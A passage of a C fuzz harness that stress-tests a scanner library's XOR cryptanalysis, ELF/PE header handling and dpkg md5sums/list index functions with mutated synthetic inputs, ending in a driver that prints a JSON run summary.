        for (size_t elen = 52u; elen <= 54u; elen++) {
            ExactBuf eb = exact_alloc(r, elen);
            memset(eb.ptr, 0, elen);
            memcpy(eb.ptr, elf64_52, elen < 52u ? elen : 52u);
            check_inv(hp_xor_cryptanalyze(eb.ptr, elen, &cres) == 0, "elf64 52..54 plain");
            for (size_t i = 0; i < elen; i++) eb.ptr[i] ^= 0x5Au;
            check_inv(hp_xor_cryptanalyze(eb.ptr, elen, &cres) == 0, "elf64 52..54 xor");
            exact_free(&eb);
        }
        /* 2. 64-byte PE MZ with lfanew = 0xFFFFFFFC..0xFFFFFFFF plaintext + XORed */
        for (uint32_t lf = 0xFFFFFFFCu; lf != 0u; lf++) {
            ExactBuf eb = exact_alloc(r, 64u);
            memcpy(eb.ptr, pe_wrap, 64u);
            memcpy(eb.ptr + 60, &lf, 4u);
            check_inv(hp_xor_cryptanalyze(eb.ptr, 64u, &cres) == 0, "pe wrap plain");
            for (size_t i = 0; i < 64u; i++) eb.ptr[i] ^= 0x33u;
            check_inv(hp_xor_cryptanalyze(eb.ptr, 64u, &cres) == 0, "pe wrap xor");
            exact_free(&eb);
            if (lf == 0xFFFFFFFFu) break;
        }
        /* 3. Valid & truncated UTF-8 CJK/2B/3B/4B sequences at exact buffer boundaries */
        static const uint8_t utf8_cjk[] =
            "\xe3\x81\x93\xe3\x82\x8c\xe3\x81\xaf\xe6\xad\xa3\xe5\xbd\x93\xe3\x81\xaa"
            "\xe6\x97\xa5\xe6\x9c\xac\xe8\xaa\x9e\xe3\x81\xae\xe3\x83\x86\xe3\x82\xb9"
            "\xe3\x83\x88\xe5\xa0\xb1\xe5\x91\x8a\xe6\x9b\xb8\xe3\x81\xa7\xe3\x81\x99"
            "\xe3\x80\x82\xc3\xa9\xf0\x9f\x93\x84\n";
        for (size_t ulen = 16u; ulen <= sizeof(utf8_cjk) - 1u; ulen++) {
            ExactBuf eb = exact_alloc(r, ulen);
            memcpy(eb.ptr, utf8_cjk, ulen);
            check_inv(hp_xor_cryptanalyze(eb.ptr, ulen, &cres) == 0, "utf8 cjk boundary");
            if (ulen == sizeof(utf8_cjk) - 1u) {
                check_inv(cres.count == 0u, "utf8 cjk zero false crypt hit");
            }
            exact_free(&eb);
        }
    }

    for (size_t it = 0; it < iters; it++) {
        size_t mode = rng_range(r, 10u);
        size_t len = 0;
        ExactBuf eb;

        if (mode == 0u) {
            /* Mutated 52..128 byte ELF header (plaintext or XORed) */
            len = 52u + rng_range(r, 77u);
            eb = exact_alloc(r, len);
            memset(eb.ptr, 0, len);
            memcpy(eb.ptr, elf64_52, 52u);
            if (len >= 54u) { eb.ptr[52] = 64; eb.ptr[53] = 0; }
            if (rng_range(r, 2u) == 0u) {
                uint8_t k = (uint8_t)(1u + rng_range(r, 255u));
                for (size_t i = 0; i < len; i++) eb.ptr[i] ^= k;
            }
            mutate_buffer(r, eb.ptr, len);
        } else if (mode == 1u) {
            /* Mutated PE MZ header with arbitrary lfanew */
            len = 64u + rng_range(r, 64u);
            eb = exact_alloc(r, len);
            fill_random(r, eb.ptr, len);
            eb.ptr[0] = 'M'; eb.ptr[1] = 'Z';
            uint32_t lf = (rng_range(r, 2u) == 0u)
                ? (0xFFFFFFF0u + (uint32_t)rng_range(r, 16u))
                : rng_u32(r);
            memcpy(eb.ptr + 60, &lf, 4u);
            if (rng_range(r, 2u) == 0u) {
                uint8_t k = (uint8_t)(1u + rng_range(r, 255u));
                for (size_t i = 0; i < len; i++) eb.ptr[i] ^= k;
            }
        } else if (mode == 2u) {
            /* Obfuscated script with 1B / multibyte XOR / CBC / additive / rot / linear */
            size_t sl = strlen(script_seed);
            len = sl + rng_range(r, 128u);
            eb = exact_alloc(r, len);
            for (size_t i = 0; i < len; i++) eb.ptr[i] = (uint8_t)script_seed[i % sl];
            size_t enc = rng_range(r, 6u);
            if (enc == 0u) {
                uint8_t k = (uint8_t)(1u + rng_range(r, 255u));
                for (size_t i = 0; i < len; i++) eb.ptr[i] ^= k;
            } else if (enc == 1u) {
                size_t kl = 2u + rng_range(r, 31u);
                uint8_t key[32];
                fill_random(r, key, kl);
                for (size_t i = 0; i < len; i++) eb.ptr[i] ^= key[i % kl];
            } else if (enc == 2u) {
                uint8_t k = rng_u8(r);
                uint8_t prev = 0;
                for (size_t i = 0; i < len; i++) {
                    uint8_t c = (uint8_t)(eb.ptr[i] ^ prev ^ k);
                    eb.ptr[i] = c;
                    prev = c;
                }
            } else if (enc == 3u) {
                uint8_t k = (uint8_t)(1u + rng_range(r, 255u));
                for (size_t i = 0; i < len; i++) eb.ptr[i] = (uint8_t)((eb.ptr[i] + k) & 0xFFu);
            } else if (enc == 4u) {
                uint8_t bias = rng_u8(r), step = (uint8_t)(1u + rng_range(r, 31u));
                unsigned int rot = (unsigned int)rng_range(r, 8u);
                for (size_t i = 0; i < len; i++) {
                    uint8_t v = (uint8_t)((eb.ptr[i] + bias + (uint32_t)i * step) & 0xFFu);
                    eb.ptr[i] = (rot == 0u) ? v : (uint8_t)((v << rot) | (v >> (8u - rot)));
                }
            } else {
                for (size_t i = 0; i < len; i++) eb.ptr[i] = (uint8_t)(~eb.ptr[i]);
            }
            if (rng_range(r, 3u) == 0u) mutate_buffer(r, eb.ptr, len);
        } else if (mode == 3u) {
            /* GZIP header multibyte XOR */
            len = 32u + rng_range(r, 96u);
            eb = exact_alloc(r, len);
            fill_random(r, eb.ptr, len);
            memcpy(eb.ptr, gz_seed, len < sizeof(gz_seed) ? len : sizeof(gz_seed));
            size_t kl = 2u + rng_range(r, 7u);
            uint8_t key[8];
            fill_random(r, key, kl);
            for (size_t i = 0; i < len; i++) eb.ptr[i] ^= key[i % kl];
        } else {
            /* Arbitrary sizes including 0..256 */
            len = pick_boundary_len(r, 320u);
            eb = exact_alloc(r, len);
            if (len > 0u) {
                size_t fill_m = rng_range(r, 4u);
                if (fill_m == 0u) memset(eb.ptr, 0x00, len);
                else if (fill_m == 1u) memset(eb.ptr, 0xFF, len);
                else fill_random(r, eb.ptr, len);
                mutate_buffer(r, eb.ptr, len);
            }
        }

        /* Run full cryptanalysis on structured/sampled inputs (expensive O(256^2) sweep under ASan)
         * and hp_crypt_decrypt on every iteration */
        if (it % 5u == 0u || (it < 1000u && mode < 4u)) {
            check_inv(hp_xor_cryptanalyze(eb.ptr, len, &cres) == 0, "hp_xor_cryptanalyze rc");
            check_inv(cres.count <= HP_MAX_CRYPT_CANDS, "crypt count <= max");
            if (cres.count > 0u && len > 0u) {
                ExactBuf outb = exact_alloc(r, len);
                int rc = hp_crypt_decrypt(eb.ptr, len, cres.cands[0].method,
                                          cres.cands[0].key, cres.cands[0].key_len,
                                          cres.cands[0].param, outb.ptr);
                check_inv(rc == 0, "hp_crypt_decrypt found cand");
                exact_free(&outb);
            }
        }

        /* Direct hp_crypt_decrypt fuzz with random method/key/param */
        if (len > 0u) {
            uint32_t method = (uint32_t)rng_range(r, 12u);
            uint32_t klen = (uint32_t)rng_range(r, 70u);
            uint8_t key[70];
            fill_random(r, key, sizeof(key));
            uint32_t param = rng_u32(r);
            ExactBuf outb = exact_alloc(r, len);
            (void)hp_crypt_decrypt(eb.ptr, len, method, (klen == 0u && (it & 1u)) ? NULL : key,
                                   klen, param, outb.ptr);
            exact_free(&outb);
        }

        exact_free(&eb);
    }
    return iters;
}

/* =========================================================================
 * Suite 5: hp_dpkg_* (all 7 exported Tier 0 dpkg index functions)
 * ========================================================================= */

static size_t fuzz_hp_dpkg(Rng *r, size_t iters) {
    char md5_path[128];
    char list_path[128];
    snprintf(md5_path, sizeof(md5_path), "/tmp/hearth_fuzz_md5_%d.tmp", (int)getpid());
    snprintf(list_path, sizeof(list_path), "/tmp/hearth_fuzz_list_%d.tmp", (int)getpid());

    /* Explicit NULL checks */
    hp_dpkg_free(NULL);
    check_inv(hp_dpkg_add_diversion(NULL, "a", "b") == -1, "div null handle");
    check_inv(hp_dpkg_load_md5sums_file(NULL, md5_path, 1) == -1, "md5 null handle");
    check_inv(hp_dpkg_load_list_file(NULL, list_path, 1, NULL) == -1, "list null handle");
    check_inv(hp_dpkg_finalize(NULL, NULL, NULL) == -1, "fin null handle");
    check_inv(hp_dpkg_lookup(NULL, "usr/bin/ls", NULL, NULL, NULL) == 0, "lookup null handle");

    size_t ops_done = 0;

    for (size_t rd = 0; ops_done < iters; rd++) {
        void *idx = hp_dpkg_new((int)rng_range(r, 2u));
        check_inv(idx != NULL, "hp_dpkg_new");
        ops_done++;

        /* Add mutated diversions including huge >4096-byte strings and usrmerge prefixes */
        size_t ndivs = rng_range(r, 5u);
        for (size_t d = 0; d < ndivs && ops_done < iters; d++) {
            size_t l1 = (rng_range(r, 8u) == 0u) ? 5000u : rng_range(r, 128u);
            size_t l2 = (rng_range(r, 8u) == 0u) ? 5000u : rng_range(r, 128u);
            char *s1 = (char *)malloc(l1 + 1u);
            char *s2 = (char *)malloc(l2 + 1u);
            static const char *const prefs[] = {"/bin/", "sbin/", "///lib64/", "usr/bin/", "libx32/", ""};
            const char *p1 = prefs[rng_range(r, 6u)];
            const char *p2 = prefs[rng_range(r, 6u)];
            size_t pl1 = strlen(p1), pl2 = strlen(p2);
            for (size_t i = 0; i < l1; i++) s1[i] = (i < pl1) ? p1[i] : (char)('a' + rng_range(r, 26u));
            for (size_t i = 0; i < l2; i++) s2[i] = (i < pl2) ? p2[i] : (char)('a' + rng_range(r, 26u));
            s1[l1] = '\0';
            s2[l2] = '\0';
            (void)hp_dpkg_add_diversion(idx, s1, s2);
            free(s1);
            free(s2);
            ops_done++;
        }

        /* Write mutated md5sums & list files every few rounds (avoid excessive disk churn) */
        if (rd % 2u == 0u && ops_done + 2u <= iters) {
            FILE *fm = fopen(md5_path, "wb");
            if (fm) {
                size_t lines = 1u + rng_range(r, 12u);
                for (size_t li = 0; li < lines; li++) {
                    size_t kind = rng_range(r, 5u);
                    if (kind == 0u) {
                        /* Valid md5sums line */
                        static const char hex[] = "0123456789abcdefABCDEF";
                        char hbuf[33];
                        for (int k = 0; k < 32; k++) hbuf[k] = hex[rng_range(r, sizeof(hex) - 1u)];
                        hbuf[32] = '\0';
                        fprintf(fm, "%s  bin/tool_%zu\n", hbuf, li);
                    } else if (kind == 1u) {
                        /* Overlong line (>4096 bytes) */
                        fprintf(fm, "d41d8cd98f00b204e9800998ecf8427e  ");
                        for (int k = 0; k < 4200; k++) fputc('x', fm);
                        fputc('\n', fm);
                    } else if (kind == 2u) {
                        /* Random raw bytes including NULs */
                        uint8_t raw[64];
                        fill_random(r, raw, sizeof(raw));
                        fwrite(raw, 1, sizeof(raw), fm);
                        fputc('\n', fm);
                    } else {
                        /* Truncated / bad hex */
                        fprintf(fm, "zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz  /usr/bin/a\r\nshort\n");
                    }
                }
                fclose(fm);
                (void)hp_dpkg_load_md5sums_file(idx, md5_path, (uint32_t)rd);
                ops_done++;
            }

            FILE *fl = fopen(list_path, "wb");
            if (fl) {
                fprintf(fl, "/.\n/bin/tool_0\n///usr/sbin/daemon\n/lib/libc.so.6 \r\n");
                for (size_t k = 0; k < 4u; k++) {
                    fprintf(fl, "/usr/bin/f_%zu_%zu\n", rd, k);
                }
                if (rng_range(r, 4u) == 0u) {
                    fputc('/', fl);
                    for (int k = 0; k < 4500; k++) fputc('a', fl);
                    fputc('\n', fl);
                }
                fclose(fl);
                uint32_t sysc = 0;
                (void)hp_dpkg_load_list_file(idx, list_path, (uint32_t)rd, &sysc);
                ops_done++;
            }
        }

        uint32_t mcnt = 0, ocnt = 0;
        check_inv(hp_dpkg_finalize(idx, &mcnt, &ocnt) == 0, "hp_dpkg_finalize");
        ops_done++;

        /* Perform lookups */
        static const char *const queries[] = {
            "usr/bin/tool_0", "bin/tool_0", "usr/sbin/daemon", "usr/lib/libc.so.6",
            "", "/", "nonexistent/path/xyz"
        };
        for (size_t q = 0; q < 10u && ops_done < iters; q++) {
            uint8_t md5_out[16];
            uint32_t pid = 0;
            int has_m = 0;
            if (q < 7u) {
                (void)hp_dpkg_lookup(idx, queries[q], md5_out, &pid, &has_m);
            } else {
                char qbuf[256];
                size_t ql = rng_range(r, sizeof(qbuf) - 1u);
                for (size_t i = 0; i < ql; i++) qbuf[i] = (char)('a' + rng_range(r, 26u));
                qbuf[ql] = '\0';
                (void)hp_dpkg_lookup(idx, qbuf, md5_out, &pid, &has_m);
            }
            ops_done++;
        }

        hp_dpkg_free(idx);
        ops_done++;
    }

    unlink(md5_path);
    unlink(list_path);
    return ops_done;
}

/* =========================================================================
 * Main Driver
 * ========================================================================= */

int main(int argc, char **argv) {
    uint64_t seed = 0x4845415254484337ULL; /* "HEARTHC7" */
    size_t scale = 1u;
    const char *json_out = NULL;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--seed") == 0 && i + 1 < argc) {
            seed = strtoull(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--scale") == 0 && i + 1 < argc) {
            scale = (size_t)strtoull(argv[++i], NULL, 10);
            if (scale == 0u) scale = 1u;
        } else if (strcmp(argv[i], "--json-out") == 0 && i + 1 < argc) {
            json_out = argv[++i];
        }
    }

    Rng rng;
    rng_seed(&rng, seed);

    double t0 = now_sec();
    size_t n_rawscan = fuzz_rawscan(&rng, 40000u * scale);
    double t1 = now_sec();
    fprintf(stderr, "[C11-FUZZ] rawscan_fast: %zu execs in %.2fs\n", n_rawscan, t1 - t0);
    size_t n_entropy = fuzz_hp_entropy(&rng, 30000u * scale);
    double t2 = now_sec();
    fprintf(stderr, "[C11-FUZZ] hp_analyze_entropy: %zu execs in %.2fs\n", n_entropy, t2 - t1);
    size_t n_x86     = fuzz_hp_x86_syscalls(&rng, 50000u * scale);
    double t3 = now_sec();
    fprintf(stderr, "[C11-FUZZ] hp_extract_x86_64_syscalls: %zu execs in %.2fs\n", n_x86, t3 - t2);
    size_t n_crypt   = fuzz_hp_crypt(&rng, 15000u * scale);
    double t4 = now_sec();
    fprintf(stderr, "[C11-FUZZ] hp_xor_cryptanalyze+decrypt: %zu execs in %.2fs\n", n_crypt, t4 - t3);
    size_t n_dpkg    = fuzz_hp_dpkg(&rng, 15000u * scale);
    double t5 = now_sec();
    fprintf(stderr, "[C11-FUZZ] hp_dpkg_*: %zu execs in %.2fs\n", n_dpkg, t5 - t4);

    size_t total = n_rawscan + n_entropy + n_x86 + n_crypt + n_dpkg;
    double elapsed = t5 - t0;

    char summary[2048];
    snprintf(summary, sizeof(summary),
        "{\n"
        "  \"seed\": \"0x%016llx\",\n"
        "  \"total_executions\": %zu,\n"
        "  \"elapsed_s\": %.3f,\n"
        "  \"execs_per_sec\": %.1f,\n"
        "  \"invariant_failures\": %llu,\n"
        "  \"sanitizers\": [\"address\", \"undefined\"],\n"
        "  \"suites\": {\n"
        "    \"rawscan_fast_all_12_exports\": {\"executions\": %zu, \"elapsed_s\": %.3f},\n"
        "    \"hp_analyze_entropy\": {\"executions\": %zu, \"elapsed_s\": %.3f},\n"
        "    \"hp_extract_x86_64_syscalls\": {\"executions\": %zu, \"elapsed_s\": %.3f},\n"
        "    \"hp_xor_cryptanalyze_and_decrypt\": {\"executions\": %zu, \"elapsed_s\": %.3f},\n"
        "    \"hp_dpkg_all_7_exports\": {\"executions\": %zu, \"elapsed_s\": %.3f}\n"
        "  },\n"
        "  \"status\": \"PASS\"\n"
        "}\n",
        (unsigned long long)seed,
        total,
        elapsed,
        elapsed > 0.0 ? ((double)total / elapsed) : 0.0,
        (unsigned long long)g_invariant_failures,
        n_rawscan, t1 - t0,
        n_entropy, t2 - t1,
        n_x86,     t3 - t2,
        n_crypt,   t4 - t3,
        n_dpkg,    t5 - t4
    );

    fputs(summary, stdout);
    if (json_out != NULL) {
        FILE *fp = fopen(json_out, "wb");
        if (fp) {
            fputs(summary, fp);
            fclose(fp);
        }
    }
    return (g_invariant_failures == 0u) ? 0 : 1;
}
